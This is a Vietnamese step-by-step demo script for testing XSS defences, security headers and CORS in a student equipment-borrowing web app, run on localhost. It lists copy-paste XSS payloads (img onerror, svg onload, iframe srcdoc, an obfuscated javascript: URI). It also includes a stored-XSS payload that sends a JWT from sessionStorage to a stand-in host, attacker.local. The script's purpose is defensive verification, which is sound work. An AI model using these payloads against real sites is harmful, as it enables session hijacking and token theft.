# Kịch bản Trình diễn (Demo) Bảo mật – Issue #3 (Nhóm 12)

Tài liệu này hướng dẫn từng bước chạy dự án **Thiết Bị 247** và tự tay thử nghiệm **các payload XSS khác nhau**, kiểm tra **Security Headers / Content-Security-Policy (CSP)** và **Strict CORS** trực tiếp trên trình duyệt cũng như PowerShell để demo với nhóm trưởng và giảng viên.

---

## 1. Khởi chạy nhanh hệ thống (Không cần cài MySQL hay khóa Gemini API)

> **Mẹo quan trọng trên Windows:** Nếu thư mục chứa code có dấu tiếng Việt (ví dụ `Downloads\bảo mật\...`), lệnh `mvnw spring-boot:run` của Maven dễ gặp lỗi mã hóa đường dẫn tiếng Việt. Hãy dùng lệnh đóng gói `.jar` rồi chạy `java -jar` dưới đây — chạy mượt 100% trên mọi thư mục!

### Cửa sổ Terminal 1 — Chạy Backend Spring Boot (cổng `8081`)

```powershell
cd quan_ly_thiet_bi_muon\backend
mvn package -DskipTests
java -jar target\backend-0.0.1-SNAPSHOT.jar --spring.profiles.active=demo-h2
```
*(Khi thấy dòng `Started BackendApplication in ... seconds` là Backend đã sẵn sàng tại `http://localhost:8081/thietbi247`. Tài khoản mặc định tự tạo: **`admin` / `admin`**).*

### Cửa sổ Terminal 2 — Chạy Frontend ReactJS + Vite (cổng `5173`)

```powershell
cd quan_ly_thiet_bi_muon\frontend
npm install --legacy-peer-deps
npm run dev
```
*(Mở trình duyệt vào địa chỉ: **`http://localhost:5173`**).*

---

## 2. Danh sách các Payload XSS dùng để copy-paste test trực tiếp trên Web

### Phần A: Test ngay trên Khung ChatBot (`http://localhost:5173` -> bấm icon 🤖 góc dưới bên phải)

1. **Test 1 — Gửi payload XSS thuần tự kích hoạt (`<img onerror>` hoặc `<svg/onload>`):**
   Copy từng dòng dưới đây dán vào ô *"Nhập tin nhắn..."* của ChatBot và nhấn **Enter**:
   ```html
   <img src=x onerror="alert('XSS_03_IMG_ONERROR')">
   ```
   ```html
   <svg/onload="alert('XSS_04_SVG_ONLOAD')">
   ```
   ```html
   <iframe srcdoc="<script>alert('XSS_06_IFRAME')</script>"></iframe>
   ```
   - **Ở bản Trước khi vá (`Before`):** Nếu AI phản hồi hoặc lặp lại mã HTML qua `CommonMark` mặc định (`escapeHtml=false`), `dangerouslySetInnerHTML` trên `ChatBotWidget.jsx` làm **nổ popup `alert(...)` ngay lập tức** trên trình duyệt mà không cần người dùng bấm chuột!
   - **Ở bản Sau khi vá (`After`):** Bộ lọc `HtmlSanitizerUtil` nhận diện toàn bộ chuỗi chỉ chứa mã độc nên chặn ngay với `HTTP 400`, khung chat hiển thị rõ:  
     `⚠️ Tin nhắn bị bộ lọc bảo mật từ chối vì chứa nội dung/mã không hợp lệ (HTTP 400).` — **Không có bất kỳ popup `alert` nào nổ!**

2. **Test 2 — Gửi câu hỏi tiếng Việt trộn lẫn nhiều loại mã độc XSS:**
   Copy dòng dưới đây dán vào khung ChatBot và nhấn **Enter**:
   ```html
   Tìm máy chiếu Epson <img src=x onerror="alert('XSS')"> <script>alert(1)</script>
   ```
   ```html
   Kiểm tra cáp HDMI <details open ontoggle="alert('XSS_05')">chi tiết</details>
   ```
   - **Ở bản Sau khi vá (`After`):** Toàn bộ thẻ `<img onerror=...>`, `<script>...</script>`, `<details open ontoggle=...>` bị cắt bỏ sạch sẽ; ChatBot chỉ tiếp nhận đúng phần câu hỏi tiếng Việt hợp lệ (`"Tìm máy chiếu Epson"`, `"Kiểm tra cáp HDMI chi tiết"`), định dạng Markdown an toàn và `DOMPurify` khóa lớp 2 trên trình duyệt.

---

### Phần B: Test Stored XSS trên Quản lý Thiết bị, Báo cáo lỗi & Thông báo

1. **Đăng nhập giao diện Web:**
   - Truy cập `http://localhost:5173/login`, đăng nhập với tài khoản `admin` / `admin`.

2. **Test trên API / Giao diện Thêm Thiết bị & Báo cáo sự cố bằng PowerShell (hoặc Postman):**
   Mở một cửa sổ PowerShell thứ 3 và chạy lần lượt các lệnh dưới đây để quan sát phản hồi trực tiếp từ máy chủ:

   ```powershell
   # Bước 1: Đăng nhập lấy JWT Token của admin
   $TOKEN = (Invoke-RestMethod -Method Post -Uri "http://localhost:8081/thietbi247/api/auth/token" `
     -ContentType "application/json" -Body '{"username":"admin","password":"admin"}').data.token

   # Bước 2: Tạo danh mục mẫu
   $CAT_ID = (Invoke-RestMethod -Method Post -Uri "http://localhost:8081/thietbi247/api/admin/category" `
     -Headers @{ Authorization = "Bearer $TOKEN" } -ContentType "application/json" `
     -Body '{"category_name":"Thiết bị Demo Bảo mật"}').data.id

   # Bước 3: Thử chèn đồng thời 3 kỹ thuật XSS vào Thiết bị (tên chứa <img onerror>, mô tả chứa <script>, ảnh chứa javascript: URI)
   $DEV = Invoke-RestMethod -Method Post -Uri "http://localhost:8081/thietbi247/api/admin/device" `
     -Headers @{ Authorization = "Bearer $TOKEN" } -ContentType "application/json; charset=utf-8" `
     -Body (@{
       productName = "Laptop Dell XPS <img src=x onerror=alert('XSS_NAME')>"
       quantity    = 5
       status      = "Sẵn sàng"
       image       = "JaVa`tScRiPt:alert('XSS_10_URL')"
       description = "<script>alert('XSS_DESC')</script> Máy trạm hiệu năng cao"
       categoryId  = $CAT_ID
     } | ConvertTo-Json)

   # Quan sát kết quả đã được làm sạch ngay trong phản hồi JSON:
   $DEV.data | Format-List id, productName, image, description
   ```
   - **Kết quả kỳ vọng trên bản `After`:**
     - `productName` chỉ còn: `Laptop Dell XPS` (đã mất `<img src=x onerror=...>`)
     - `image` trở thành chuỗi rỗng `""` (đã chặn giao thức giả `JaVa\tScRiPt:...`)
     - `description` chỉ còn: `Máy trạm hiệu năng cao` (đã mất `<script>...</script>`)
   - Mở trình duyệt vào trang **`http://localhost:5173/devices`** -> Thiết bị hiển thị hoàn toàn sạch sẽ, không còn thẻ HTML/script thô như bản `Before`!

3. **Test Stored XSS trên Báo cáo sự cố (`ErrorReport`) và Thông báo (`Notification`):**
   ```powershell
   # Tạo phiếu mượn và phê duyệt kèm Lý do chứa mã độc <script> (sinh Thông báo cho người dùng)
   $RB_ID = (Invoke-RestMethod -Method Post -Uri "http://localhost:8081/thietbi247/api/admin/request_borrow" `
     -Headers @{ Authorization = "Bearer $TOKEN" } -ContentType "application/json; charset=utf-8" `
     -Body (@{ device_id = $DEV.data.id; borrowReason = "Mượn demo"; dueDate = "2026-12-30T17:00" } | ConvertTo-Json)).data.id

   $APP_ID = (Invoke-RestMethod -Uri "http://localhost:8081/thietbi247/api/admin/approval/REQUEST_BORROW" `
     -Headers @{ Authorization = "Bearer $TOKEN" }).data[0].id

   Invoke-RestMethod -Method Put -Uri "http://localhost:8081/thietbi247/api/admin/approval" `
     -Headers @{ Authorization = "Bearer $TOKEN" } -ContentType "application/json; charset=utf-8" `
     -Body (@{ id = $APP_ID; status = "APPROVED"; reason = "Đồng ý <script>alert('XSS_NOTI')</script> nhận tại phòng 102" } | ConvertTo-Json) | Out-Null

   # Thử gửi Báo cáo lỗi CHỈ CHỨA MÃ ĐỘC XSS -> Sẽ bị chặn HTTP 400 Bad Request!
   curl.exe -i -X POST "http://localhost:8081/thietbi247/api/admin/error_report" `
     -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" `
     -d "{\"requestBorrow_id\":\"$RB_ID\",\"description\":\"<script>alert('PURE_XSS')</script>\"}"

   # Thử gửi Báo cáo lỗi trộn văn bản tiếng Việt + payload đánh cắp JWT -> Mã độc bị cắt sạch, giữ lại tiếng Việt!
   Invoke-RestMethod -Method Post -Uri "http://localhost:8081/thietbi247/api/admin/error_report" `
     -Headers @{ Authorization = "Bearer $TOKEN" } -ContentType "application/json; charset=utf-8" `
     -Body (@{
       requestBorrow_id = $RB_ID
       description      = "Màn hình nhấp nháy <img src=x onerror=\"fetch('http://attacker.local/?jwt='+sessionStorage.getItem('accessToken'))\">"
     } | ConvertTo-Json)
   ```
   - Mở trình duyệt vào **`http://localhost:5173/notification`** để kiểm tra thông báo sạch sẽ (`"Đồng ý nhận tại phòng 102"`).

---

## 3. Kiểm tra nhanh Security Headers / CSP & Strict CORS (10 giây)

Chạy ngay trên PowerShell (hoặc bấm `F12 -> tab Network` trên trình duyệt):

```powershell
# 1. Kiểm tra đầy đủ 7 HTTP Security Headers & Content-Security-Policy
curl.exe -i http://localhost:8081/thietbi247/api/admin/device

# 2. Kiểm tra chặn CORS Preflight với Header lạ của kẻ tấn công -> Kỳ vọng: HTTP 403 Forbidden
curl.exe -i -X OPTIONS http://localhost:8081/thietbi247/api/admin/device `
  -H "Origin: http://localhost:5173" `
  -H "Access-Control-Request-Method: POST" `
  -H "Access-Control-Request-Headers: X-Custom-Attacker-Header"

# 3. Kiểm tra chặn CORS từ website giả mạo -> Kỳ vọng: HTTP 403 Forbidden
curl.exe -i -X OPTIONS http://localhost:8081/thietbi247/api/admin/device `
  -H "Origin: https://evil-attacker.example" `
  -H "Access-Control-Request-Method: POST" `
  -H "Access-Control-Request-Headers: Authorization"
```

---

## 4. Chạy bộ kiểm thử tự động 12 Payload XSS (Maven JUnit)

```powershell
cd quan_ly_thiet_bi_muon\backend
mvn test
```
- **Kết quả kỳ vọng:** `Tests run: 3, Failures: 0, Errors: 0, Skipped: 0` — `BUILD SUCCESS`, in ra bảng tổng hợp kết quả `PASS` cho toàn bộ 12 payload XSS (`XSS-01` đến `XSS-12`).
